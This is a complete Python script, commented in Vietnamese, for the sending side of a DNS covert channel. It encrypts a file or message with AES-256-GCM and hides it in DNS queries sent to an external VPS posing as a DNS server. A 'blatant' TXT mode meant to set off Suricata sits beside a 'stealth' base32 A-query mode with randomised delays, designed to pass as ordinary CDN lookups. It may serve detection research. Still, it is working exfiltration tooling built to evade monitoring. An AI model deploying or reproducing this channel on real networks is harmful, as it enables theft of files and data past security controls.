#!/usr/bin/env python3
"""
DNS Covert Channel — Sender (Client)
======================================
Giấu dữ liệu trong DNS query gửi tới VPS (DNS server giả).
Hỗ trợ 2 kỹ thuật:
  1. blatant  — TXT query, data rõ ràng trong subdomain (Suricata phát hiện)
  2. subdomain — A query, data mã hóa base32 trong subdomain (stealth)

Chạy trên Windows, KHÔNG cần quyền Administrator.

Ví dụ:
  python dns_sender.py --mode subdomain --target 1.2.3.4 --key "MySecret"
"""

import argparse
import base64
import configparser
import os
import random
import socket
import struct
import sys
import time
from hashlib import sha256
from pathlib import Path

try:
    from Crypto.Cipher import AES
except ImportError:
    sys.exit("[!] pip install pycryptodome")


# ═══════════════════════════════════════════════════════
#  Crypto: AES-256-GCM
# ═══════════════════════════════════════════════════════

def derive_key(passphrase: str) -> bytes:
    return sha256(passphrase.encode("utf-8")).digest()

def encrypt(plaintext: bytes, passphrase: str) -> bytes:
    key = derive_key(passphrase)
    nonce = os.urandom(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    ct, tag = cipher.encrypt_and_digest(plaintext)
    return nonce + ct + tag


# ═══════════════════════════════════════════════════════
#  DNS Packet Builder (thủ công — không cần thư viện)
# ═══════════════════════════════════════════════════════

def build_dns_query(domain: str, qtype: int = 1, tx_id: int = None) -> bytes:
    """
    Tự xây gói DNS query theo RFC 1035.
    qtype: 1 = A, 16 = TXT
    """
    if tx_id is None:
        tx_id = random.randint(0, 0xFFFF)

    # Header: ID, Flags(standard query, recursion desired), QDCOUNT=1
    header = struct.pack("!HHHHHH",
                         tx_id,     # Transaction ID
                         0x0100,    # Flags: standard query, RD=1
                         1,         # Questions
                         0, 0, 0)   # Answer, Authority, Additional

    # Question section: encode domain name
    qname = b""
    for label in domain.split("."):
        encoded = label.encode("ascii")
        if len(encoded) > 63:
            raise ValueError(f"DNS label quá dài ({len(encoded)} > 63): {label}")
        qname += bytes([len(encoded)]) + encoded
    qname += b"\x00"  # Root label

    question = qname + struct.pack("!HH", qtype, 1)  # QTYPE, QCLASS=IN

    return header + question


def parse_dns_response(data: bytes) -> dict:
    """Parse DNS response cơ bản."""
    if len(data) < 12:
        return {"error": "too short"}
    tx_id = struct.unpack("!H", data[0:2])[0]
    flags = struct.unpack("!H", data[2:4])[0]
    rcode = flags & 0x0F
    return {"tx_id": tx_id, "rcode": rcode, "raw": data}


# ═══════════════════════════════════════════════════════
#  Hằng số
# ═══════════════════════════════════════════════════════

TUNNEL_DOMAIN = "tun.local"
BLATANT_DOMAIN = "tun.vpnoverdns.com"

# Base32 cho subdomain (DNS-safe: a-z, 2-7, không padding)
def b32_encode(data: bytes) -> str:
    return base64.b32encode(data).decode("ascii").rstrip("=").lower()

def b32_decode(s: str) -> bytes:
    # Thêm padding lại
    s = s.upper()
    pad = (8 - len(s) % 8) % 8
    s += "=" * pad
    return base64.b32decode(s)


# ═══════════════════════════════════════════════════════
#  Channel 1: BLATANT (TXT query — dễ bị phát hiện)
# ═══════════════════════════════════════════════════════

def send_blatant(target: str, encrypted_data: bytes, session_id: str, port: int = 53):
    """
    Gửi toàn bộ data trong 1 TXT query với subdomain dài bất thường.
    Suricata bắt dựa trên: TXT query, subdomain dài, entropy cao.
    """
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(5)

    # Handshake: TXT query to exact tun.vpnoverdns.com — triggers ET Open sid:2018438
    sock.sendto(build_dns_query(BLATANT_DOMAIN, qtype=16), (target, port))
    _recv_ignore(sock)
    time.sleep(0.1)
    print(f"    [BLATANT] Handshake TXT → {BLATANT_DOMAIN}")

    # Base64 encode (cho dài và đáng ngờ hơn)
    b64data = base64.b64encode(encrypted_data).decode("ascii")

    # Chia thành labels (max 63 chars mỗi label)
    labels = [b64data[i:i+60] for i in range(0, len(b64data), 60)]
    domain = ".".join(labels) + f".exfil.{session_id}.{BLATANT_DOMAIN}"

    if len(domain) > 253:
        print(f"    [BLATANT] Data quá lớn cho 1 query, chia nhỏ...")
        chunk_size = 120
        for i in range(0, len(b64data), chunk_size):
            chunk = b64data[i:i+chunk_size]
            labels = [chunk[j:j+60] for j in range(0, len(chunk), 60)]
            seq = i // chunk_size
            domain = ".".join(labels) + f".{seq:02x}.{session_id}.{BLATANT_DOMAIN}"
            query = build_dns_query(domain, qtype=16)  # TXT
            sock.sendto(query, (target, port))
            time.sleep(0.05)
    else:
        query = build_dns_query(domain, qtype=16)  # TXT query
        sock.sendto(query, (target, port))

    try:
        resp, _ = sock.recvfrom(4096)
    except socket.timeout:
        pass
    sock.close()
    print(f"    [BLATANT] Gửi TXT query, domain={len(domain)} chars → DỄ BỊ PHÁT HIỆN")


# ═══════════════════════════════════════════════════════
#  Channel 2: SUBDOMAIN (storage covert channel — stealth)
# ═══════════════════════════════════════════════════════

def send_subdomain(target: str, encrypted_data: bytes, session_id: str,
                   cfg: dict, port: int = 53):
    """
    Giấu data trong subdomain của A query bình thường.
    Mỗi query mang ~30 byte data encoded base32.
    Trông giống hostname CDN/analytics bình thường.

    Format: <base32_chunk>.<seq_hex>.<session>.tun.local
    Query type: A (phổ biến nhất, không đáng ngờ)

    Giao thức:
      seq=00: START — data = tổng số chunk (hex)
      seq=01..N: DATA
      seq=N+1: END — data = CRC32 (hex)
    """
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(3)

    delay_min = cfg.get("dns_delay_min", 0.05)
    delay_max = cfg.get("dns_delay_max", 0.15)

    # Base32 encode toàn bộ encrypted data
    encoded = b32_encode(encrypted_data)

    # Chia thành chunks vừa 1 DNS label (max 63 chars, dùng 50 cho an toàn)
    chunk_size = 50
    chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
    total = len(chunks)

    print(f"    [SUBDOMAIN] {total} query + 2 control = {total + 2} DNS queries")

    # --- START ---
    domain = f"{total:04x}.00.{session_id}.{TUNNEL_DOMAIN}"
    query = build_dns_query(domain, qtype=1)
    sock.sendto(query, (target, port))
    _recv_ignore(sock)
    time.sleep(random.uniform(delay_min, delay_max))

    # --- DATA ---
    for i, chunk in enumerate(chunks):
        seq = i + 1
        domain = f"{chunk}.{seq:02x}.{session_id}.{TUNNEL_DOMAIN}"
        query = build_dns_query(domain, qtype=1)
        sock.sendto(query, (target, port))
        _recv_ignore(sock)
        time.sleep(random.uniform(delay_min, delay_max))

        if (seq) % 20 == 0 or seq == total:
            print(f"      → {seq}/{total} queries sent")

    # --- END with CRC32 ---
    import binascii
    crc = binascii.crc32(encrypted_data) & 0xFFFFFFFF
    domain = f"{crc:08x}.{total + 1:02x}.{session_id}.{TUNNEL_DOMAIN}"
    query = build_dns_query(domain, qtype=1)
    sock.sendto(query, (target, port))
    _recv_ignore(sock)

    sock.close()
    print(f"    [SUBDOMAIN] Hoàn tất — CRC32=0x{crc:08X}")


def _recv_ignore(sock):
    """Nhận response nhưng không cần xử lý (tránh buffer đầy)."""
    try:
        sock.recvfrom(4096)
    except socket.timeout:
        pass


# ═══════════════════════════════════════════════════════
#  Main
# ═══════════════════════════════════════════════════════

def load_config():
    cfg = {}
    config_path = Path(__file__).resolve().parent.parent / "config.ini"
    if config_path.exists():
        cp = configparser.ConfigParser()
        cp.read(str(config_path))
        if "general" in cp:
            cfg["target_ip"] = cp["general"].get("target_ip", "")
            cfg["psk"] = cp["general"].get("psk", "")
        if "channels" in cp:
            for k in ["dns_delay_min", "dns_delay_max"]:
                if k in cp["channels"]:
                    cfg[k] = float(cp["channels"][k])
    return cfg


def main():
    cfg = load_config()

    parser = argparse.ArgumentParser(
        description="DNS Covert Channel Sender",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--mode", "-m", choices=["blatant", "subdomain"],
                        required=True, help="Kỹ thuật: blatant | subdomain")
    parser.add_argument("--target", "-t", default=cfg.get("target_ip", ""),
                        help="IP VPS (DNS server)")
    parser.add_argument("--key", "-k", default=cfg.get("psk", ""),
                        help="Pre-shared key AES-256-GCM")
    parser.add_argument("--port", "-p", type=int, default=53,
                        help="DNS port (mặc định: 53)")
    parser.add_argument("--file", "-f", help="Đọc data từ file")
    parser.add_argument("--message", "-M", help="Gửi 1 message rồi thoát")
    args = parser.parse_args()

    if not args.target:
        sys.exit("[!] Chưa cấu hình target IP. Dùng --target hoặc sửa config.ini")
    if not args.key:
        sys.exit("[!] Chưa có PSK. Dùng --key hoặc sửa config.ini")

    mode_names = {
        "blatant":   "🔴 BLATANT (TXT query — IDS phát hiện)",
        "subdomain": "🟢 SUBDOMAIN (A query — stealth)",
    }

    print("=" * 65)
    print(f"  DNS Covert Channel Sender — {mode_names[args.mode]}")
    print(f"  Target: {args.target}:{args.port} | Encryption: AES-256-GCM")
    print("=" * 65)

    if args.file:
        file_path = Path(args.file)
        if not file_path.exists():
            sys.exit(f"[!] File không tồn tại: {args.file}")
        raw_data = file_path.read_bytes()
        print(f"\n[*] Đọc file: {args.file} ({len(raw_data)} bytes)")
        _send_data(args.target, raw_data, args.key, args.mode, cfg, args.port)
        return

    if args.message:
        _send_data(args.target, args.message.encode("utf-8"),
                   args.key, args.mode, cfg, args.port)
        return

    # Interactive
    print("Nhập dữ liệu để gửi. Gõ 'exit' để thoát.\n")
    while True:
        try:
            msg = input(f"[{args.mode}] >> ").strip()
            if not msg:
                continue
            if msg.lower() in ("exit", "quit"):
                break
            _send_data(args.target, msg.encode("utf-8"),
                       args.key, args.mode, cfg, args.port)
        except (KeyboardInterrupt, EOFError):
            break
    print("\n[*] Đã thoát.")


def _send_data(target: str, raw_data: bytes, key: str, mode: str,
               cfg: dict, port: int):
    session_id = f"{random.randint(0, 0xFFFF):04x}"
    encrypted = encrypt(raw_data, key)

    print(f"\n[*] Plaintext: {len(raw_data)}B → Encrypted: {len(encrypted)}B")
    print(f"[*] Session: {session_id}")

    t0 = time.time()

    if mode == "blatant":
        send_blatant(target, encrypted, session_id, port)
    elif mode == "subdomain":
        send_subdomain(target, encrypted, session_id, cfg, port)

    elapsed = time.time() - t0
    throughput = (len(raw_data) * 8) / elapsed if elapsed > 0 else 0
    print(f"[*] Thời gian: {elapsed:.2f}s | Throughput: {throughput:.1f} bps\n")


if __name__ == "__main__":
    main()
